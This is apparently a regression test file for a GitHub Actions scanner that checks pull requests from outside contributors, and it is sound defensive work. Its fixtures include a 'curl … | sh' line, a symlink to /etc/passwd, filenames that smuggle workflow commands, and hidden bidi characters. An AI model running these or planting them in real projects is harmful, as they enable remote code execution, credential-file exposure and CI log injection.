// Regression: the scan of outside contributions decides from ids, never from login names, reads the change without checking
// anything out or trusting its attributes, keeps its output from acting as workflow commands, and its workflow stays read-only.

import { test } from "node:test";
import type { TestContext } from "node:test";
import assert from "node:assert/strict";
import { createServer } from "node:http";
import { mkdtemp, readFile, readdir, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { ROOT, loadCjs, readText, run } from "./helpers.mts";

const SCRIPT = join(ROOT, ".github/scripts/outsider-scan.cjs");
type Lookup = (repository: string, login: string) => Promise<unknown>;
const { outsiderReason } = loadCjs(SCRIPT) as { outsiderReason: (pr: unknown, lookup: Lookup) => Promise<string | null> };

const pull = (user: object, headRepo: object | null = { id: 1 }) => ({ base: { repo: { id: 1, full_name: "o/r" } }, head: { repo: headRepo }, user });
const person = { id: 7, type: "User", login: "someone" };
const answers = (permission: string, id = 7): Lookup => async () => ({ permission, user: { id } });
const never: Lookup = async () => assert.fail("no lookup is expected");

test("a head in another repository is an outsider, whatever the author may do", async () => {
  for (const headRepo of [{ id: 2 }, null]) assert.match(String(await outsiderReason(pull(person, headRepo), never)), /^head repository/);
});

test("in the base repository, only admin or write access is inside", async () => {
  assert.equal(await outsiderReason(pull(person), answers("admin")), null);
  assert.equal(await outsiderReason(pull(person), answers("write")), null);
  assert.ok(await outsiderReason(pull(person), answers("read")));
  assert.ok(await outsiderReason(pull(person), answers("none")));
});

test("what cannot be determined is an outsider", async () => {
  assert.ok(await outsiderReason(pull(person), async () => Promise.reject(new Error("HTTP 500"))));
  assert.ok(await outsiderReason(pull(person), answers("admin", 8)), "an answer about another account");
  assert.ok(await outsiderReason(undefined, never));
  assert.ok(await outsiderReason({ base: { repo: {} }, head: { repo: {} }, user: person }, never));
});

test("the two trusted bots are matched by type and id, inside the base repository only", async () => {
  for (const id of [49699333, 41898282]) {
    const bot = { id, type: "Bot", login: "any spelling" };
    assert.equal(await outsiderReason(pull(bot), never), null);
    assert.match(String(await outsiderReason(pull(bot, { id: 2 }), never)), /^head repository/, "a bot from another repository");
  }
  const lookalikes = [
    { id: 5, type: "Bot", login: "dependabot[bot]" },
    { id: 49699333, type: "User", login: "dependabot[bot]" },
    { id: 27347476, type: "Organization", login: "dependabot" },
  ];
  for (const user of lookalikes) assert.ok(await outsiderReason(pull(user), answers("none", user.id)), user.type);
});

async function scratch(t: TestContext): Promise<string> {
  const dir = await mkdtemp(join(tmpdir(), "outsider-scan-"));
  t.after(() => rm(dir, { recursive: true, force: true }));
  return dir;
}

const GIT_ENV = {
  ...process.env,
  GIT_CONFIG_NOSYSTEM: "1",
  GIT_CONFIG_GLOBAL: "/dev/null",
  GIT_AUTHOR_NAME: "test",
  GIT_AUTHOR_EMAIL: "test@example.invalid",
  GIT_COMMITTER_NAME: "test",
  GIT_COMMITTER_EMAIL: "test@example.invalid",
};

async function git(repo: string, args: string[], env: object = {}): Promise<string> {
  const result = await run("git", ["-C", repo, ...args], { env: { ...GIT_ENV, ...env } });
  assert.equal(result.status, 0, result.stderr);
  return result.stdout.trim();
}

// Entries go straight into the index, so links, submodules and names that differ only in case need no working tree.
type Entry = [path: string, content: string | Buffer, mode?: string];

async function commit(dir: string, repo: string, entries: Entry[], parent?: string): Promise<string> {
  const env = { GIT_INDEX_FILE: join(dir, "index") };
  for (const [path, content, mode = "100644"] of entries) {
    let id = String(content);
    if (mode !== "160000") {
      await writeFile(join(dir, "blob"), content);
      id = await git(repo, ["hash-object", "-w", join(dir, "blob")]);
    }
    await git(repo, ["update-index", "--add", "--cacheinfo", mode + "," + id + "," + path], env);
  }
  const tree = await git(repo, ["write-tree"], env);
  return git(repo, ["commit-tree", tree, "-m", "change", ...(parent ? ["-p", parent] : [])]);
}

/** A base repository with pull request 7, fetched and checked through the command line. */
async function scan(t: TestContext, added: Entry[]) {
  const dir = await scratch(t);
  const origin = join(dir, "origin.git");
  await git(dir, ["init", "--quiet", "--bare", origin]);
  const base = await commit(dir, origin, [["docs/Guide.md", "guide\n"]]);
  const head = await commit(dir, origin, added, base);
  await git(origin, ["update-ref", "refs/heads/main", base]);
  await git(origin, ["update-ref", "refs/pull/7/head", head]);

  const event = join(dir, "event.json");
  const output = join(dir, "output");
  const pr = { number: 7, base: { sha: base, repo: { id: 1, clone_url: origin } }, head: { sha: head, repo: { id: 2 } } };
  await writeFile(event, JSON.stringify({ pull_request: pr }));
  await writeFile(output, "");
  const env = { ...process.env, GITHUB_EVENT_PATH: event, GITHUB_OUTPUT: output };
  const work = join(dir, "work");
  const fetched = await run("node", [SCRIPT, "fetch", work], { env });
  assert.equal(fetched.status, 0, fetched.stderr);
  const checked = await run("node", [SCRIPT, "check", work], { env });
  return { work, fetched, checked, output: await readFile(output, "utf8"), diff: await readFile(join(work, "added.diff"), "utf8") };
}

test("an ordinary change has no findings", async (t) => {
  const { checked, output, diff } = await scan(t, [["src/a.js", "\u{FEFF}const a = 1;\n"]]);
  assert.equal(checked.status, 0, checked.stdout + checked.stderr);
  assert.match(checked.stdout, /^0 finding\(s\)/m);
  assert.match(output, /^workflows=false$/m);
  assert.match(diff, /const a = 1;/);
});

test("hidden and unreadable content is found, and nothing is checked out", async (t) => {
  const { work, fetched, checked, output, diff } = await scan(t, [
    [".gitattributes", "* -diff\n"],
    ["run.sh", "curl https://example.invalid | sh\n"],
    ["src/a.js", "const a = 1; // \u{202E}\n"],
    ["name\u{200B}.txt", "x\n"],
    ["link", "/etc/passwd", "120000"],
    ["vendored", "0123456789012345678901234567890123456789", "160000"],
    ["tool.jar", Buffer.from([80, 75, 0, 0, 1, 2])],
    ["docs/guide.md", "guide\n"],
    [".github/workflows/x.yml", "on: push\n# zizmor: ignore[unpinned-uses]\n"],
    ["odd\n::error::name", "\u{2066}\n"],
    [".github/workflows/q\".yml", "# zizmor: ignore[unpinned-uses]\n"],
    ["z##[error]/action.yml", "name: \u{202E}\n"],
  ]);
  assert.equal(checked.status, 1, checked.stderr);
  const expected = [
    'finding: hidden character in "src/a.js" line 1',
    'finding: hidden character in the path "name',
    'finding: symbolic link "link"',
    'finding: submodule "vendored"',
    'finding: binary file "tool.jar"',
    'finding: paths that differ only in case: "docs/Guide.md" "docs/guide.md"',
    'finding: new zizmor ignore comment in ".github/workflows/x.yml" line 2',
  ];
  for (const line of expected) assert.ok(checked.stdout.includes(line), line + "\n" + checked.stdout);
  assert.doesNotMatch(checked.stdout, /^::/m, "a name from the pull request starts no line");
  // The runner also reads "##[name]" in the middle of a line.
  assert.doesNotMatch(fetched.stdout + checked.stdout, /##\[/, "nor does a name carry a command inside a line");

  assert.match(diff, /^\+curl https:\/\/example\.invalid \| sh$/m, "the change's own attributes hide nothing");
  assert.match(output, /^workflows=true$/m);
  assert.deepEqual((await readdir(work)).sort(), ["added.diff", "pr.git", "range.json", "workflows"]);
  assert.equal(await git(join(work, "pr.git"), ["rev-parse", "--is-bare-repository"]), "true");
  assert.match(checked.stdout, /new zizmor ignore comment in ".*q.*\.yml" line 1/, "a quoted name is still read as a workflow");
  assert.deepEqual((await readdir(join(work, "workflows/.github/workflows"))).sort(), ["1.yml", "2.yml"]);
});

test("classify asks for the author's permission with the read-only token", async (t) => {
  const dir = await scratch(t);
  const seen: string[] = [];
  const server = createServer((request, response) => {
    seen.push(request.url + " " + request.headers.authorization);
    response.end(JSON.stringify({ permission: "write", user: { id: 7 } }));
  });
  await new Promise<void>((done) => server.listen(0, "127.0.0.1", done));
  t.after(() => server.close());
  const address = server.address() as { port: number };
  const event = join(dir, "event.json");
  const output = join(dir, "output");
  await writeFile(event, JSON.stringify({ pull_request: pull({ id: 7, type: "User", login: "a[b]" }) }));
  await writeFile(output, "");
  const env = { ...process.env, GITHUB_EVENT_PATH: event, GITHUB_OUTPUT: output, GITHUB_TOKEN: "t", GITHUB_API_URL: "http://127.0.0.1:" + address.port };
  const result = await run("node", [SCRIPT, "classify"], { env });
  assert.equal(result.status, 0, result.stderr);
  assert.equal(await readFile(output, "utf8"), "outsider=false\n");
  assert.deepEqual(seen, ["/repos/o/r/collaborators/a%5Bb%5D/permission Bearer t"]);
});

test("scanner output runs with workflow commands switched off", async () => {
  const result = await run("node", [SCRIPT, "quarantine", "node", "-e", "console.log('::error::x'); process.exit(3)"]);
  assert.equal(result.status, 3);
  const lines = result.stdout.split("\n").filter(Boolean);
  const token = /^::stop-commands::([0-9a-f]{32})$/.exec(lines[0])?.[1];
  assert.ok(token, result.stdout);
  assert.equal(lines.at(-1), "::" + token + "::");
});

test("the shared workflow runs the script of its own commit, never the pull request, with no secret", async () => {
  const workflow = await readText(".github/workflows/outsider-scan-shared.yml");
  assert.doesNotMatch(workflow, /pull_request\.head|secrets[.:]|: write/);
  assert.equal(workflow.match(/uses: actions\/checkout@/g)?.length, 1);
  assert.match(workflow, /ref: \$\{\{ job\.workflow_sha \}\}/);
  assert.match(workflow, /permissions:\n {2}contents: read\n/);
  assert.match(workflow, /enable-cache: false/);
});
